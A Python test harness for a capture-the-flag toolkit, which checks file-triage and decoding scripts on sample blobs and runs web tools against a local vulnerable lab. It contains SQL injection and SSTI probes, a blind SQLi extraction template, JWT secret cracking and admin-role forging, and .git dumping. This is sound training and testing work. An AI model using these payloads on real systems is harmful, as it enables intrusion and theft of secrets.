#!/usr/bin/env python3
"""Test every toolkit script against real inputs.

    python3 challenges/shared/scripts/tests/run_tests.py         # shared tools only (no network)
    python3 challenges/shared/scripts/tests/run_tests.py --lab challenges/web/scripts/lab   # also web tools against the local lab

Each test runs the script as a user would (subprocess, real CLI arguments) and checks
for an expected substring in its output. Results go to tests/TEST_RESULTS.md.
"""
from __future__ import annotations

import argparse
import base64
import gzip
import hashlib
import os
import platform
import socket
import subprocess
import sys
import tempfile
import time
import zlib
from datetime import datetime, timezone
from pathlib import Path

HERE = Path(__file__).resolve().parent
CHALLENGES = HERE.parents[2]          # challenges/
TK = CHALLENGES                        # "shared/x.py" -> challenges/shared/scripts/x.py, "web/x.py" -> challenges/web/scripts/x.py
PY = sys.executable
RESULTS: list[tuple[str, str, bool, str]] = []


def run(script, *args, stdin=None):
    p = subprocess.run([PY, str(CHALLENGES / script.split("/")[0] / "scripts" / script.split("/", 1)[1]), *map(str, args)], capture_output=True, text=True,
                       input=stdin, timeout=120)
    return p.returncode, p.stdout + p.stderr


def check(name, script, expect, *args, stdin=None, rc=None):
    code, out = run(script, *args, stdin=stdin)
    ok = all(e in out for e in ([expect] if isinstance(expect, str) else expect))
    if rc is not None:
        ok = ok and code == rc
    RESULTS.append((script, name, ok, out.strip().splitlines()[-1][:110] if out.strip() else "(no output)"))
    print(f"{'PASS' if ok else 'FAIL'}  {script:38} {name}")
    if not ok:
        print("      output:", out[:800].replace("\n", "\n      "))
    return out


def shared_tests(tmp: Path):
    # --- sample artifacts ---
    png = (b"\x89PNG\r\n\x1a\n" + b"\x00" * 30 + b"IEND\xaeB`\x82" + b"PK\x03\x04" + b"FLAG{appended_zip}")
    (tmp / "image.jpg").write_bytes(png)                      # wrong extension on purpose
    elf = b"\x7fELF\x02\x01\x01" + b"\x00" * 50 + b"GCC: (Ubuntu 13.2.0) 13.2.0\x00/bin/sh\x00gets\x00http://c2.lab.test/x\x00"
    (tmp / "chall").write_bytes(elf)
    xored = bytes(b ^ 0x42 for b in b"junk FLAG{xor_single_byte} junk")
    (tmp / "blob.bin").write_bytes(b"\x00" * 16 + xored + b"\x00" * 16
                                   + base64.b64encode(b"zzFLAG{b64_inside}zz")
                                   + b" " + "FLAG{wide}".encode("utf-16-le")
                                   + b" " + b"SYNT{ebg_guvegrra}")
    words = tmp / "words.txt"
    words.write_text("123456\npassword\nletmein\nsunshine\n")

    check("magic bytes + extension mismatch", "shared/file_triage.py",
          ["PNG image", "EXTENSION MISMATCH", "after IEND", "ZIP container"], tmp / "image.jpg")
    check("ELF detection", "shared/file_triage.py", ["ELF executable", "checksec"], tmp / "chall")
    check("plain flag in appended data", "shared/flag_search.py", "FLAG{appended_zip}", tmp / "image.jpg")
    check("xor / base64 / utf16 / rot13", "shared/flag_search.py",
          ["[xor 0x42]  FLAG{xor_single_byte}", "[base64]  FLAG{b64_inside}", "[utf16le]  FLAG{wide}",
           "[rot13]  FLAG{rot_thirteen}"], tmp / "blob.bin", "--xor")
    check("stdin input", "shared/flag_search.py", "FLAG{from_stdin}", "-", stdin="x FLAG{from_stdin} y")
    check("md5 identified", "shared/hash_identifier.py", ["MD5", "-m 0"], hashlib.md5(b"x").hexdigest())
    check("bcrypt identified", "shared/hash_identifier.py", ["bcrypt", "3200"],
          "$2b$12$" + "a" * 53)
    check("sha256 cracked from wordlist", "shared/hash_identifier.py", "CRACKED [sha256]: sunshine",
          hashlib.sha256(b"sunshine").hexdigest(), "-w", words)
    check("categorised strings", "shared/strings_analyzer.py",
          ["== urls", "http://c2.lab.test/x", "== dangerous_calls", "gets", "== fingerprints", "GCC: ("],
          tmp / "chall")
    nested = base64.b64encode(b"FLAG{hex_in_base64}".hex().encode()).decode()
    check("base64 -> hex chain", "shared/encoding_detector.py",
          ["[base64", "[hex", "flag-like: FLAG{hex_in_base64}"], nested)
    gz = base64.b64encode(gzip.compress(b"FLAG{gzip_layer}")).decode()
    check("base64 -> gzip chain", "shared/encoding_detector.py", "FLAG{gzip_layer}", gz)
    check("binary", "shared/encoding_detector.py", "FLAG{bin}",
          " ".join(f"{b:08b}" for b in b"FLAG{bin}"))
    check("morse", "shared/encoding_detector.py", "SOS HELP", "... --- ... / .... . .-.. .--.")
    check("plain words are NOT decoded", "shared/encoding_detector.py", "no known encoding", "hello world",
          rc=1)


def port_open(port):
    with socket.socket() as s:
        s.settimeout(0.3)
        return s.connect_ex(("127.0.0.1", port)) == 0


def web_tests(lab: Path, tmp: Path):
    sys.path.insert(0, str(lab))
    subprocess.run([PY, "setup_lab.py"], cwd=lab, check=True, capture_output=True)
    procs = []
    if port_open(5000):
        sys.exit("port 5000 busy; stop the running lab first")
    procs.append(subprocess.Popen([PY, "app.py"], cwd=lab, stdout=subprocess.DEVNULL,
                                  stderr=subprocess.DEVNULL))
    for _ in range(50):
        if port_open(5000):
            break
        time.sleep(0.2)
    try:
        B = "http://localhost:5000"
        check("cookies decoded + hints", "web/http_inspector.py",
              ["session_data=", "decoded: base64 -> {\"user\": \"guest\"", "missing security headers"],
              f"{B}/cookie/login")
        check("comments + flag in HTML", "web/http_inspector.py",
              ["HTML comments", "qa:qa-pass-2026", "FLAG{comments_ship_to_production}"], f"{B}/about")
        check("pickle cookie detected", "web/http_inspector.py", "Python pickle", f"{B}/prefs")
        words = tmp / "dirs.txt"
        words.write_text("admin\nbackup\nstaging-portal-7f3a\nrobots.txt\ndb.sql\n")
        check("403 dir found, recursion, extension", "web/directory_enum_helper.py",
              ["403", "/backup/", "200", "/backup/db.sql.bak", "/staging-portal-7f3a/"],
              B + "/", "-w", words, "-x", ".bak", "--depth", "2")
        check("SQLi differential", "web/response_analyzer.py",
              ["ERR:SQL", "STATUS"], f"{B}/sqli/products?q=FUZZ", "-p", "wid", "-p", "wid'",
              "-p", "wid' -- -")
        check("SSTI reflection/eval visible", "web/response_analyzer.py",
              ["LEN", "'{{7*7}}'"], f"{B}/greet?name=FUZZ", "-p", "abc", "-p", "{{7*7}}")
        check("blind extraction (sqlite)", "web/blind_extractor.py", "FLAG{one_bit_at_a_time}",
              f"{B}/blind/check?username=admin' AND ({{COND}})-- -",
              "--expr", "(SELECT secret FROM vault)", "--true-if-contains", '"available":false')
        import requests
        tok = requests.post(f"{B}/jwt/login").json()["token"]
        check("jwt decode", "web/jwt_inspector.py", ['"role": "user"', "HS256 (shared secret)"], "decode", tok)
        wl = tmp / "jwt_words.txt"
        wl.write_text("\n".join(["secret", "password", "admin", "sunshine"]))
        check("jwt crack", "web/jwt_inspector.py", "secret found after 4 candidates", "crack", tok, "-w", wl)
        out = check("jwt forge", "web/jwt_inspector.py", "eyJ", "forge", tok, "--set", "role=admin",
                    "--secret", "sunshine")
        forged = out.strip().splitlines()[-1]
        r = requests.get(f"{B}/jwt/admin", headers={"Authorization": f"Bearer {forged}"})
        ok = "FLAG{weak_hmac_secret_cracked}" in r.text
        RESULTS.append(("web/jwt_inspector.py", "forged token accepted by server", ok, r.text.strip()[:100]))
        print(f"{'PASS' if ok else 'FAIL'}  {'web/jwt_inspector.py':38} forged token accepted by server")
        check("crawl: forms, JS endpoints, comments", "web/source_mapper.py",
              ["/static/app.js", "HTML comments", "qa:qa-pass-2026"], B + "/")
        out_dir = tmp / "dumped"
        check("git dump + history", "web/git_dumper.py",
              ["pack pack-", "move API key to environment", "initial deploy"],
              f"{B}/deploy/.git/", out_dir)
        log = subprocess.run(["git", "-C", str(out_dir), "log", "-p"], capture_output=True, text=True).stdout
        ok = "FLAG{git_history_never_forgets}" in log
        RESULTS.append(("web/git_dumper.py", "secret recovered from history", ok, "git log -p"))
        print(f"{'PASS' if ok else 'FAIL'}  {'web/git_dumper.py':38} secret recovered from history")
    finally:
        for p in procs:
            p.terminate()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--lab", help="path to challenges/web/scripts/lab to also test web tools")
    a = ap.parse_args()
    with tempfile.TemporaryDirectory() as t:
        tmp = Path(t)
        shared_tests(tmp)
        if a.lab:
            web_tests(Path(a.lab).resolve(), tmp)
    passed = sum(r[2] for r in RESULTS)
    lines = ["# Toolkit Test Results", "",
             f"- Run: {datetime.now(timezone.utc).strftime('%Y-%m-%d %H:%M UTC')}",
             f"- Python {platform.python_version()} on {platform.system()}",
             f"- **{passed}/{len(RESULTS)} checks passed**"
             + ("" if a.lab else " (web tools not run: pass --lab)"), "",
             "| Script | Check | Result | Last output line |", "|---|---|---|---|"]
    lines += [f"| `{s}` | {n} | {'PASS' if ok else 'FAIL'} | `{o.replace('|', '/')}` |"
              for s, n, ok, o in RESULTS]
    (HERE / "TEST_RESULTS.md").write_text("\n".join(lines) + "\n")
    print(f"\n{passed}/{len(RESULTS)} passed")
    return 0 if passed == len(RESULTS) else 1


if __name__ == "__main__":
    sys.exit(main())
